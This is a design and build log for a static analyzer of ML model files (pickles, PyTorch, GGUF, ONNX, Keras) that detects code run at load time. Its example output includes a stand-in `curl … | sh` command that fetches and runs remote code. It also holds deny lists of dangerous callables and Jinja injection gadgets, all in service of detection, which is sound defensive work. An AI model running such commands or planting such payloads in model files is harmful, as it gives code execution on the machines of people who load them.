# Kraftwerk for ML model files: pickle, GGUF and friends (plan)

Status: M1 (pickle), M2 (GGUF), M3 (Studio) and M4 (extras) done, see "M1/M2/M3 as built" and "M4 as built" at the end. Read with `docs/design.md`, `docs/webui.md`
and one of the existing non-native front ends (`docs/wasm-design.md`,
`docs/dex-design.md`) for how a format gets its own session, panes and
agent tools.

## Goal

Open the files machine-learning models ship in and answer the questions a
reverse engineer or a security reviewer asks about them:

1. **What runs when this file is loaded?** PyTorch checkpoints (`.pt`,
   `.pth`, `.bin`, `.ckpt`), NumPy object arrays and joblib files are
   Python pickles: a small stack-based bytecode whose `GLOBAL`/`REDUCE`
   opcodes import and call arbitrary Python callables. A malicious model
   runs code on `torch.load()`. Kraftwerk shows the opcodes, evaluates them
   statically into pseudo-Python (`os.system("curl … | sh")`) and lists
   every callable the load would import and call, with a verdict.
2. **Is this file well formed, and what is in it?** GGUF (llama.cpp /
   ggml) holds metadata, a tensor directory and weights. It has **no
   code, no opcodes, no call graph**: the computation graph is in
   llama.cpp's source, selected by the `general.architecture` string.
   Kraftwerk validates every count, size and offset (parser bugs in GGUF
   readers have been the attack surface), shows the metadata and the
   tensor table, draws the layer structure from the tensor names, and
   shows the one program a GGUF does carry: the **chat template** (Jinja),
   with a lint for template injection.
3. Later: ONNX (an explicit operator graph), Keras (`Lambda` layers with
   marshaled Python bytecode), safetensors (header check only: no code by
   design).

So yes, GGUF files open, but as a viewer and validator, not with opcodes
or a call graph; that part applies to pickles.

Soundness rule as everywhere in Kraftwerk: nothing is executed. Pickles
are evaluated by our own static interpreter that builds a description of
what would happen; no Python, no `pickle.loads`, no `torch.load`. Templates
are parsed, not rendered with a real Jinja engine. What the static
evaluation cannot decide stays explicit (`<unknown: result of torch._utils._rebuild_tensor_v2(...)>`).

Non-goals for v1: judging weights (backdoors in the numbers are not
visible statically; at most per-tensor statistics, see M4), running
models, HDF5 (`.h5` Keras files), TensorFlow SavedModel graphs.

## Formats

### Pickle (protocols 0–5)

- **Opcodes** (~70): stack and mark (`MARK`, `POP`, `POP_MARK`, `DUP`),
  constants (`INT`, `BININT*`, `LONG*`, `FLOAT`, `BINFLOAT`, strings and
  bytes in every width, `NONE`, `NEWTRUE/FALSE`), containers (`EMPTY_*`,
  `APPEND(S)`, `SETITEM(S)`, `ADDITEMS`, `TUPLE*`, `FROZENSET`), memo
  (`PUT`, `BINPUT`, `LONG_BINPUT`, `GET*`, `MEMOIZE`), framing (`PROTO`,
  `FRAME`), out-of-band buffers (`BYTEARRAY8`, `NEXT_BUFFER`,
  `READONLY_BUFFER`) and the dangerous ones: `GLOBAL`, `STACK_GLOBAL`,
  `INST`, `OBJ`, `REDUCE`, `BUILD` (calls `__setstate__`), `NEWOBJ(_EX)`,
  `EXT1/2/4` (copyreg extension registry), `PERSID`/`BINPERSID`
  (persistent load: PyTorch's storages).
- **No control flow**: a pickle is straight-line code; the "graph" is the
  data flow through the stack and the memo. That makes exact static
  evaluation possible: every value is a constant, a container, a symbolic
  call result or a reference to a persistent id.
- **Obfuscation seen in the wild** (the survey to confirm with samples):
  callables reached through `getattr`/`builtins.eval`/`operator.attrgetter`
  chains, names built from memoized strings via `STACK_GLOBAL`,
  `__reduce__` payloads hidden in nested objects, several pickles
  concatenated (the legacy torch format reads more than one; scanners that
  stop at the first `STOP` miss the rest), payloads in unused memo slots,
  bogus or oversize `FRAME` lengths, protocol 0 text opcodes inside a
  binary pickle, and zip tricks (below).

### PyTorch containers

- **Zip format** (`torch.save` since 1.6): `<name>/data.pkl` (the pickle),
  `<name>/data/<n>` (raw storages, named by the persistent ids),
  `version`, `byteorder`, optional `.data/serialization_id`. Read with the
  existing `ZipArchive` (`include/kraftwerk/Dex/Apk.h`), moved to
  `lib/Support` when the second user arrives. Checks: local header vs
  central directory disagreement, duplicate names (which one does
  `torch.load` take?), several `*.pkl` files, data outside entries.
- **TorchScript** (`torch.jit.save`): the same zip plus `code/__torch__/…`
  with Python-like **source** and `constants.pkl`; shown as text with the
  calls it makes (`torch.ops.*`, `__torch__` classes); an `exec`-like
  construct there is flagged.
- **Legacy format**: a magic number pickle, a protocol pickle, `sys_info`,
  then the data pickle and raw storages, all concatenated: every pickle in
  the file is disassembled, not only the first.
- NumPy `.npy` with `dtype=object` and joblib dumps are plain pickles
  after their header; `.npz` is a zip of `.npy`.

### GGUF (v1–v3)

- Header: magic `GGUF`, `uint32` version, `uint64` tensor count, `uint64`
  key/value count (v1: 32-bit counts).
- Metadata: `gguf_string` key (`uint64` length + bytes), `uint32` type,
  value; types `UINT8`…`INT64`, `FLOAT32/64`, `BOOL`, `STRING`, `ARRAY`
  (element type + `uint64` count + elements; nested arrays).
- Tensor infos: name, `uint32` dimension count, `uint64` dims, `uint32`
  ggml type, `uint64` offset relative to the data section, which starts at
  the next multiple of `general.alignment` (default 32).
- **Validation** (each finding names the field, its file offset and why):
  counts and lengths that cannot fit in the file; string lengths past the
  end; dimension count above `GGML_MAX_DIMS` (4); element count or byte
  size overflow (`ne0*ne1*…*type_size`); `ne0` not a multiple of the
  quantization block size; unknown type ids (key value types and ggml
  tensor types); offsets not aligned, out of the file, or overlapping
  another tensor; duplicate keys and tensor names; array nesting depth and
  total size; alignment not a power of two; a version we do not know;
  metadata that contradicts the tensors (`<arch>.block_count` vs the
  `blk.N` tensors present, embedding length vs tensor shapes).
- **Views**: metadata as a typed tree (long arrays such as the token list
  paged, with search); the tensor table (name, shape, type, bytes, offset,
  bits per weight); a structure view built from the tensor names
  (`token_embd`, `blk.N.attn_q/k/v/output`, `ffn_gate/up/down`, `*_norm`,
  `output`; MoE experts, per-layer quantization mix); the tokenizer
  (model, special tokens, added tokens; tokens that look like hidden
  control sequences).
- **Chat template** (`tokenizer.chat_template`, also
  `tokenizer.chat_template.<name>`): shown with Jinja highlighting and a
  **lint**: access to dunder attributes (`__class__`, `__globals__`,
  `__subclasses__`, `__builtins__`, `__import__`, `__init__`), the `attr`
  filter and `|map(attribute=…)` reaching them, `self`, `cycler`,
  `joiner`, `namespace`, `lipsum` used as gadgets, string concatenation
  that builds such names, very long or deeply nested templates. Also
  compared with a table of hashes of well-known templates (Llama, Qwen,
  Mistral, Gemma, ChatML) so "unchanged" is stated and a modified one is
  shown as a diff. Instructions the template injects into every prompt
  (a hidden system message) are pointed out as text.
- Optional (M4): per-tensor statistics on demand (NaN/Inf, all zero,
  extreme values) after dequantizing the common types.

### Later formats

- **ONNX**: protobuf decoded by hand (no protobuf dependency), the
  operator graph shown with the existing graph view, custom operator
  domains and external data paths (`../` in an external data location)
  flagged.
- **Keras v3** (`.keras` is a zip with `config.json`): `Lambda` layers
  carry marshaled Python bytecode (base64 in the config): disassemble it
  (a CPython bytecode decoder per version) and list its calls.
- **safetensors**: an 8-byte length, a JSON header and the data: header
  checks only (offsets, overlaps, dtypes), the "no code" verdict.

## Pickle analysis

1. **Decode** into an opcode list with offsets, arguments and the pickle
   it belongs to (several per file).
2. **Static evaluation**: a stack machine over abstract values
   (`Const`, `List`, `Dict`, `Tuple`, `Global(module, name)`,
   `Call(callee, args, kwargs)`, `PersistentRef(id)`, `Build(obj, state)`,
   `Unknown`). The memo is exact. Malformed streams (stack underflow, a
   `GET` of an unset slot, missing `STOP`, trailing bytes) give a finding,
   not a failure: evaluation continues where it can.
3. **Outputs**:
   - **Opcodes view**: offset, opcode, argument, stack depth after it;
     the dangerous opcodes highlighted; hover shows the value it pushed.
   - **Pseudo-Python view**: one statement per call that matters,
     memo slots as variables:
     ```python
     _0 = os.system("curl -s http://x/a | sh")
     model = collections.OrderedDict([("fc.weight", torch._utils._rebuild_tensor_v2(storage("0", torch.FloatStorage, "cpu", 4096), 0, (64, 64), (64, 1), False, OrderedDict()))])
     ```
     PyTorch's tensor rebuilding is folded into `tensor(fc.weight: float32[64,64] from data/0)`
     so normal checkpoints read as a short list of tensors.
   - **Imports and calls list**: every `module.name` the load imports,
     whether it is called, with its constant arguments.
4. **Verdict**, per callable: *allowed* (a list of what PyTorch, NumPy
   and scikit-learn checkpoints legitimately use: `torch._utils._rebuild_*`,
   `collections.OrderedDict`, `torch.*Storage`, `numpy.core.multiarray._reconstruct`,
   `numpy.dtype`, …), *dangerous* (`os.*`, `subprocess.*`, `builtins.eval/exec/compile/__import__/getattr/open`,
   `posix.system`, `nt.system`, `runpy`, `importlib`, `pickle.loads`,
   `marshal.loads`, `types.FunctionType/CodeType`, `socket`, `requests`,
   `webbrowser`, `ctypes`, `shutil`, …) or *unknown* (anything else).
   The file verdict is the worst of its callables, with the reason
   chain shown (`getattr(builtins, "ev"+"al")` resolves to `builtins.eval`
   when the arguments are constant).
5. Matches what `torch.load(weights_only=True)` would accept, so the
   report can also say "loads with weights_only" or name the first global
   it would reject.

## Studio and the agent

- A `ModelSession` (like `WasmSession`/`DexSession`): opened by content
  sniffing (zip with `*.pkl`, pickle `PROTO` byte, `GGUF` magic, NumPy
  magic, ONNX later), its own panes:
  - **Overview**: format, container entries, verdict and findings
    (clickable: they jump to the opcode, field or tensor).
  - **Pickle**: Opcodes | Pseudo-Python | Calls tabs; per pickle in the file.
  - **GGUF**: Metadata, Tensors, Structure, Tokenizer, Template (with
    the lint marks in the gutter); Hex view shared with the native UI.
- Server routes `/api/model/*`; one-shot tools for lit tests:
  `model_info`, `pickle_disasm`, `pickle_eval`, `pickle_calls`,
  `gguf_validate`, `gguf_tensors`, `gguf_metadata`, `template_lint`.
- Agent tools of the same names, so "is this checkpoint safe to load?"
  is answered from the evaluation, not guessed.

## Validation

- Test inputs are only our own files, generated in the tests:
  - pickles written by a small Python script with the standard `pickle`
    module (protocols 0–5, `__reduce__` payloads that are never loaded,
    only written), plus hand-assembled byte streams for malformed and
    obfuscated cases (concatenated pickles, memo tricks, `STACK_GLOBAL`
    name building, oversize frames);
  - PyTorch-shaped zips built with Python's `zipfile` and a pickle that
    uses the same globals and persistent ids as `torch.save` (no torch
    needed);
  - GGUF files from our own writer script (valid ones, and one per
    validation rule with exactly that field broken);
  - templates: known templates' text is not copied; tests use our own
    small templates, and the known-template table stores hashes only.
- Cross-check against Python's `pickletools.dis` for the opcode list
  (same offsets and arguments) on every generated pickle.
- No third-party model files in the repository; real models are tried
  by hand only.

## Code layout

- `include/kraftwerk/ML/`, `lib/ML/`: `Pickle.{h,cpp}` (decoder and
  static evaluator), `PickleVerdict.cpp` (lists), `TorchContainer.cpp`,
  `Gguf.{h,cpp}` (parser and validator), `Jinja.{h,cpp}` (lexer, parser,
  lint), later `Onnx.cpp`, `Keras.cpp`, `PyBytecode.cpp`.
- `include/kraftwerk/Service/ModelSession.h`, `lib/Service/ModelSession.cpp`,
  `lib/Service/ModelTools.cpp`.
- `web/src/components/ModelPanes.tsx`.
- `test/ML/` with the generator scripts in `test/Inputs/ml/`.

## Milestones

- **M1 Pickle**: decoder, static evaluator, pseudo-Python, calls list and
  verdict; PyTorch zip and legacy containers; NumPy/joblib headers; tools
  and lit tests.
- **M2 GGUF**: parser, validator, metadata/tensor/structure/tokenizer
  data; template extraction; Jinja parser and lint; known-template hashes.
- **M3 Studio**: `ModelSession`, panes, findings navigation, agent tools.
- **M4 Extras**: TorchScript code view, safetensors check, per-tensor
  statistics, ONNX graph, Keras `Lambda` bytecode.

## Risks

- The allowed list decides false positives: kept small and explicit, with
  "unknown" as its own verdict rather than folded into "dangerous".
- Pickle evaluation of huge checkpoints: the pickle part is small (the
  weights are in separate storages), but legacy files interleave them;
  the decoder skips raw storage bytes by their declared sizes.
- Jinja is a big language: the parser covers what chat templates use
  (statements `if`/`for`/`set`/`macro`/`call`/`filter`, expressions,
  filters, tests); anything else is a "not parsed" finding, never a crash.
- GGUF evolves (new ggml types, new keys): unknown types are findings,
  and the type table is one place to extend.

## Open decisions

- Order: settled, M1 (pickle) first as recommended (2026-12-08).
- One `ModelSession` for all formats, or a session per format? (decide at
  M3; `analyzeModelFile` already sniffs every format behind one entry
  point, which suits one session.)
- Do verdicts block anything (e.g. the agent refusing to suggest loading),
  or only report? So far they only report; `kraftwerk-model --fail-on=`
  gives an exit status for CI, opt-in.

## M1 as built (2026-12-08)

- **Library** `lib/ML` (`KraftwerkML`, links zlib only):
  - `Pickle.cpp`: opcode table (all 68 opcodes, protocols 0-5) and decoder.
    Arguments are read exactly as pickletools reads them (escape_decode for
    `STRING`/`GLOBAL` lines, raw-unicode-escape, surrogatepass UTF-8 kept
    as WTF-8, `00`/`01` booleans, two's complement longs as `APInt`).
    Framing checks: FRAME past the end, opcodes crossing a frame end, a
    new frame before the current one ends, STOP inside a frame. Protocol
    above 5, PROTO not first, opcodes above the declared protocol. A
    `BuildHook` lets a caller skip raw bytes after a BUILD (joblib).
  - `PickleEval.cpp`: the abstract Unpickler (stack, mark stack with
    Python's quirks such as POP on an empty stack popping a mark, exact
    memo). Folds calls whose result is known: `getattr` on a module or
    import (dotted names), `__import__`/`importlib.import_module`,
    `operator.attrgetter(...)(obj)`, `operator.add`/`concat` on str or
    bytes, `str.join`, `chr`, `_codecs.encode(s, "latin1")` (protocol 2
    bytes), `codecs.decode` (rot13, hex, base64, latin1, utf-8),
    `base64.b64decode`/`binascii.a2b_base64`/`unhexlify`/`bytes.fromhex`.
    `torch._tensor._rebuild_from_type_v2(func, type, args, state)` records
    the inner `func(*args)` call. Reachability from the loaded object marks
    payloads run only for their effect ("result unused"). BUILD on an
    import (attribute writes on a class or module) is its own finding.
    Values live in a `ValueArena` that unlinks them on release (memo
    cycles, a million nested lists); printing has a character budget (memo
    sharing can describe exponentially large trees).
  - Pseudo-Python: a statement per call that is not allowed or whose
    result is unused, memo slots as `_N`, folded calls printed as their
    value with `# = ...`; torch rebuilds as `tensor(float32[64, 64], data/0)`
    and `Parameter(...)`; long dicts and filled `OrderedDict`s one entry
    per line.
  - `PickleVerdict.cpp`: allowed / dangerous / unknown lists, Python 2
    module names mapped (`__builtin__`, `copy_reg`, ...), any dunder part
    of a dotted name is dangerous, sklearn and `torch.nn.modules` classes
    (capitalized, undotted names) allowed. `weights_only` is an
    approximation: torch's default allowed globals (no `add_safe_globals`,
    no NumPy), computed (getattr) names rejected, INST/OBJ/EXT rejected.
  - `ModelFile.cpp`: sniffing and containers. Own zip reader with zip64
    (big checkpoints) that keeps the layout: local vs central name and
    method, duplicate names, encrypted entries, bytes in no entry (a
    pickle there is decoded and judged, marked "not read by the loader"),
    a pickle that also parses as a zip. PyTorch zip: `version`,
    `byteorder`, storages referenced by `data.pkl` checked against
    `<prefix>/data/<key>` entries and their sizes, several `data.pkl`,
    extra `.pkl` entries, TorchScript `code/` counted (not analyzed yet).
    Legacy torch: the five pickles, storages skipped by their element
    counts and types, anything after them decoded and flagged. Plain
    files: every concatenated pickle, trailing bytes. NumPy `.npy` (1.x,
    2.x, 3.x headers; object arrays are pickles; data size vs header),
    `.npz`. joblib: plain, zlib and gzip; the raw array bytes joblib
    writes after a `NumpyArrayWrapper`'s BUILD (alignment byte and
    padding, shape x itemsize; object arrays as a nested pickle) are
    skipped. xz/bzip2/lz4/zstd are named, not decompressed.
- **Tool** `kraftwerk-model FILE [--emit=summary|calls|python|disasm|ops]
  [--pickle=NAME|N] [--no-fold-tensors] [--max-string=N]
  [--fail-on=dangerous|unknown]`; `ops` is the canonical listing for the
  pickletools cross-check.
- **Tests** `test/ML/{pickletools,pickle-verdict,malformed,containers,numpy}.test`;
  inputs written by `test/Inputs/ml/make-models.py` (stand-in `torch`,
  `joblib` and `numpy.dtype` modules registered only in the generator, so
  neither torch nor joblib is needed), `test/Inputs/ml/pickletools-ops.py`
  prints pickletools' view in the same canonical form. Lit feature
  `numpy` for the `.npy`/`.npz` test.
- **Robustness**: 3,000 mutated inputs x 4 output modes without a crash;
  a million nested lists, a million MARKs, 40 levels of 64-way memo
  sharing and 5,000 nested dicts each run in under 0.4 s.
- **Not checked against the real libraries**: torch and joblib are not
  installed here, so the containers follow their source's layout as
  imitated by our generator. Try a real `torch.save` file, a legacy one
  and a `joblib.dump` (plain and compressed) when available.
- Next: M2 (GGUF), or M3 (`ModelSession`, Studio panes, agent tools);
  the server one-shot tools listed above (`model_info`, `pickle_disasm`,
  ...) come with M3 and can wrap `analyzeModelFile`.

## M2 as built (2026-12-08)

- **`lib/ML/Gguf.cpp`**: GGUF v1-v3 in either byte order (big-endian
  detected from the version field), metadata types 0-12, the ggml type
  table (ids, block size, bytes per block; up to MXFP4 = 39). Never fails:
  everything unreadable is a finding with its file offset.
  - Header and metadata: unknown version, counts that cannot fit in the
    file, strings past the end, unknown value types (the rest cannot be
    read), nested arrays (llama.cpp rejects them), duplicate keys,
    `general.alignment` not a u32 power of two.
  - Tensors: names of 64 bytes or more, duplicates, more than 4
    dimensions, negative dimensions, element/byte count overflow, first
    dimension not a multiple of the block size, offsets not aligned, data
    past the end, overlaps, llama.cpp's exact layout (back to back in info
    order, padded; the first mismatch as a warning, then a count), bytes
    after the last tensor, non-zero padding.
  - Unknown ggml types (newer than the table, or a fork's own: one real
    file has type 42) are a warning per type; the size is the distance to
    the next tensor's data, shown as `~N` bytes, and the layout check
    resumes after it.
  - Consistency: architecture present (not required in shards after the
    first of a gguf-split model: `split.no` > 0), `block_count` vs the
    `blk.N` tensors, `embedding_length` vs `token_embd`, vocabulary vs
    `token_embd` rows, scores/token_type lengths, special token ids in
    range, `expert_count`, template key types.
  - Tokens (also findings): bidirectional overrides, zero-width
    characters, normal tokens that look like special markers,
    user-defined tokens that hold sentence-like text.
  - Views: summary (incl. split shard N of M), metadata, tensors (bits per
    weight), structure (layer stacks `blk.N`, `v.blk.N`, ...; layers
    grouped into kinds by their tensor sets, the other kinds shown as
    +added/-missing against the most common; index lists compacted as
    `0,2,4-6,3-39/4`; quantization mix overall and per layer), tokenizer.
- **`lib/ML/Jinja.cpp`**: lexer and recursive-descent parser after
  jinja2's own (precedence, filters/tests binding tighter than unary minus,
  whitespace control, `{% raw %}`, trim_blocks as chat renderers set it);
  `generation`, `with`, `autoescape`, `do`, loop controls parsed. Nothing
  is rendered. Nesting is capped (256 levels of tree height, a recursion
  budget of 4x that): deeper input is a parse error, every walk stays
  bounded. Lint:
  - error (dangerous): a dunder attribute (`x.__class__`, `x['__class__']`),
    `attr`/`map`/`selectattr`/... with a dunder attribute name (dotted
    names split), a dunder built from pieces (`~`, `+`, `*`, `join`,
    `reverse`, `[::-1]`, `replace`, `lower`/`upper`, `format`), `str.format`
    with field access.
  - warning (unknown): private attributes, `attr` at all, a computed
    attribute name, gadget names (`self`, `cycler`, `joiner`, `lipsum`,
    `config`, `request`, ...), a string naming a dunder, `include`/
    `import`/`extends`, syntax errors, unknown statements, more than
    64 KiB, nesting deeper than 32.
  - Text runs of 6 or more words the template emits, with "always" or
    "conditional" (hidden system prompts).
  - SHA-256 of the text and a known-template lookup. The built-in table
    is empty (no template texts here to hash); `--known-templates=FILE`
    loads lines `SHA256 NAME`. With hashes only, a modified template
    cannot be diffed against its original: a match or no match.
- **`ModelFile`**: GGUF sniffed first by its magic; `gguf` holds the
  parsed file, `templates` each chat template (`tokenizer.chat_template`
  as "default", `tokenizer.chat_template.NAME`) with its lint. The verdict
  is the worst template verdict; the file itself is "no code".
- **Tool**: `kraftwerk-model --emit=metadata|tensors|structure|tokenizer|
  template|lint|ast [--template=NAME] [--max-items=N]
  [--known-templates=FILE]`, `--jinja` for a template file on its own,
  `--fail-on` for GGUF too.
- **Tests**: `test/ML/{gguf,gguf-errors,template-lint,jinja-crosscheck}.test`;
  `test/Inputs/ml/make-gguf.py` writes a valid file (little/big endian,
  v1), one file per validation rule, our own templates (benign and
  hostile) and the cases seen in real files (unknown type, second shard,
  vision stack). `jinja-crosscheck.py` checks parse agreement with jinja2
  on 50 templates (feature `jinja2`).
- **Real files**: seven local GGUFs (0.9-40 GB: two MoE models in four
  quantizations, split shards, two vision projectors, a fork architecture
  with a custom quant type) parse in 0.05 s and about 128 MB each (only
  the header is touched); their three chat templates parse identically
  with jinja2 (plus the `generation` extension) and lint clean. Fuzzing
  (1500 mutated files and templates, every view) found no crash.

## M3 as built (2026-12-08)

- **`ModelSession`** (`lib/Service/ModelSession.cpp`): opens files whose
  extension is a model extension (`.pkl .pickle .pt .pth .ckpt .bin .npy
  .npz .joblib .gguf .sav .dat .model`) and whose content
  `looksLikeModelFile` accepts, or any file with the GGUF magic;
  executables never. The file is mapped, analyzed once, served as JSON:
  overview (format, verdict, entries, pickles, templates, every finding
  with a navigation target `hex|pickle|tensor|metadata|template`, worst
  first), one pickle (disassembly with the file offset per line,
  pseudo-Python, calls, callees, findings), GGUF metadata/tensors/
  structure/tokenizer, a chat template (text, lint, syntax tree), hex.
  `extra` in the SQLite sidecar like the other sessions (opening a file
  in Studio creates `FILE.kraftwerk.db` next to it).
- **Server**: `state.model` first in `currentSessionJson`/`openSession`
  (kind `"model"`), routes `/api/model/overview`, `/api/model/pickle?unit=`,
  `/api/model/gguf/{metadata,tensors,structure,tokenizer}`,
  `/api/model/template?name=`, `/api/model/hex?offset=&len=`; `/api/extra`,
  the agent loop, `/api/agent/tools`, `/api/agent/tool` and the one-shot
  `kraftwerk-server FILE --tool=NAME --tool-args=JSON`.
- **Agent tools** (`ModelTools.cpp`): `model_info`, `pickle_disasm`
  (`from_offset`, `max_lines`), `pickle_eval`, `pickle_calls`,
  `gguf_validate`, `gguf_metadata` (`filter`), `gguf_tensors` (`filter`),
  `gguf_structure`, `gguf_tokenizer`, `template_text`, `template_lint`,
  `template_ast`, `hexdump`. The system prompt states that nothing is
  executed and asks for offsets.
- **Studio** (`web/src/components/ModelPanes.tsx`): its own dock per
  kind, layouts kept apart for GGUF and pickle files. Overview (findings
  first: a click jumps to the opcode, tensor, metadata key, template line
  or bytes; pickles, templates, GGUF header, container entries; a text
  view of the summary), Pickle (Opcodes with unknown/dangerous calls
  marked | Pseudo-Python | Calls), Chat Template (lint marks at the
  findings, findings and emitted text below, syntax tree), Metadata (with
  the full value of a key), Tensors, Structure/Tokenizer, Hex, Agent.
  Highlighters for pseudo-Python, pickle disassembly and Jinja in
  `web/src/lang/languages.ts`. Checked in headless Firefox: both docks
  render, a finding click scrolls the opcode view to its offset.
- **Tests**: `test/ML/agent-tools.test` (every tool through the one-shot
  CLI). Full suite: 175 passed, 1 unsupported.
- **Open**: the toolbar still shows the native-binary controls (as for
  WebAssembly); the Agent pane's "Context" line shows only native
  contexts; the known-template table is empty; no real torch/joblib
  files tried yet.


## M4 as built (2026-12-08)

Tried on real files (`~/tests/pytorch_test`): a `.pth` state dict (30
float32 CUDA tensors; allowed, weights_only loads), the same model traced
(`torch.jit.trace`) and as safetensors. No real ONNX or Keras files were
at hand (and no onnx/keras Python packages): those are tested with
generated inputs only.

- **TorchScript pickles** (`rejudgeTorchScript` in `ModelFile.cpp`):
  torch.jit.load reads them with its C++ unpickler, which imports no
  Python. `__torch__.a.b.C` is allowed when `code/__torch__/a/b.py`
  exists (unknown otherwise: the load fails); `torch.jit._pickle.*`,
  storages and the rebuild functions are its own handlers; any other name
  is unknown (refused), with a warning when Python's pickle would have
  called something dangerous. Only archives with `constants.pkl` count as
  TorchScript (as torch.load decides); without it a warning, and data.pkl
  is judged as a pickle. `traced_inputs.pkl` is not an "extra .pkl".
- **TorchScript code** (`lib/ML/TorchScript.cpp`): the `code/**/*.py`
  files are tokenized (strings and comments skipped); every called name is
  judged by namespace: `aten::`/`prim::`/other libtorch operators allowed,
  `aten::save` and file writers dangerous, `aten::from_file` and custom
  operator namespaces unknown (a custom op needs its library loaded),
  foreign Python modules and builtins unknown (TorchScript would not
  compile them). Calls in `__setstate__` run at load, `forward` when the
  model is used. The real traced model: 55k lines in 0.03 s, 31 operators,
  36 own classes, allowed. `--emit=code [--code-file=F]`, Studio Code pane
  (Code / Calls / Report), agent tool `torchscript_code`.
- **safetensors**: u64 length + JSON header; checks the JSON, dtype x
  shape against data_offsets, data past the end, gaps, overlaps, bytes
  after the last tensor, non-string `__metadata__` values, unknown dtypes,
  headers over 100 MB. Verdict "no code (safetensors holds data only)".
- **Tensors and statistics** (`lib/ML/Tensors.cpp`): one tensor table for
  GGUF, safetensors, PyTorch pickles (state dicts walked through dicts,
  setstate, buildState and lists; names like `model.sa1.mlp.0.weight`),
  NumPy and ONNX initializers. Statistics on demand from the mapped file:
  min/max/mean/std (Welford), NaN, Inf and zero counts, for float32/64,
  F16, BF16, FP8 E4M3/E5M2, integers and GGUF Q8_0. Strided views and
  compressed zip entries are listed but not read. Matches numpy on the
  real .pth, safetensors and a BF16 GGUF; the 909 MB mmproj GGUF in 2.3 s.
  `--emit=tensors|stats`, Tensors pane with a stats footer, agent tools
  `tensor_list` and `tensor_stats`.
- **ONNX** (`lib/ML/Onnx.cpp`): protobuf decoded by hand (fuzzed). Graph,
  subgraphs, functions, initializers. Checks: external data paths
  (absolute or `..`: dangerous; missing or out of range: error), custom
  operator domains (unknown: a library has to be loaded; `ai.onnx.contrib`
  Py* ops warned: they run Python), SSA, topological order, undefined
  inputs, missing opset imports, initializer sizes. Verdict "ONNX holds no
  code" unless those fire. `--emit=graph` (lines end `@0x<offset>`), Graph
  pane, agent tool `onnx_graph`.
- **Keras** (`lib/ML/Keras.cpp`, `lib/ML/PyCode.cpp`): `.keras` zips
  (`config.json`, `metadata.json`) and legacy `.h5` (the `model_config`
  attribute found by its JSON text; HDF5 itself is not parsed). The config
  is walked for (1) Lambda layers: base64 of `marshal.dumps(code)`, in
  Keras 3 `__lambda__` objects and tf.keras `[code, defaults, closure]`;
  (2) every `{"module", "class_name"}` object: Keras imports the module and
  takes the attribute, judged with the pickle allowed list (`keras.*`
  allowed; `os.system` etc. dangerous; others unknown; custom objects
  unknown, since the loader must provide them). Keras 3 refuses Lambdas
  unless `safe_mode=False`, but tf.keras and Keras 2 run them, and Keras
  before 3.9 imports `"function"` references even in safe mode, so both
  are reported. The marshal decoder reads code objects in the 3.11+,
  3.8-3.10 and 3.0-3.7 layouts (reference cycles cut); the 3.14
  disassembler uses a table generated from CPython
  (`scripts/ml/gen-py-opcodes.py` -> `lib/ML/PyOpcodes314.inc`) and agrees
  with `dis` on all 69483 instructions of 22 stdlib modules plus edge
  cases (`test/ML/pycode-crosscheck.test`, needs Python 3.14). Other
  versions show names, locals and constants. A code object is dangerous
  when it names `eval`/`exec`/`__import__`/`os`/`subprocess`/`system` and
  the like, or `getattr` together with a dunder constant; any other code
  is unknown. `--emit=lambdas|config`, `kraftwerk-model --pycode FILE`
  (raw marshal or .pyc), Keras pane (Report / Lambdas / Config), agent
  tools `keras_config` and `keras_lambdas`.
- Tests: `torchscript-safetensors.test`, `onnx.test`, `keras.test`,
  `pycode-crosscheck.test`, STATS in `gguf.test`; inputs from
  `test/Inputs/ml/make-ts-st.py`, `make-onnx.py`, `make-keras.py`.
- Open: the server writes its `FILE.kraftwerk.db` sidecar next to the
  opened file, also for model files in user directories; real ONNX and
  Keras files untried; HDF5 weights not parsed.
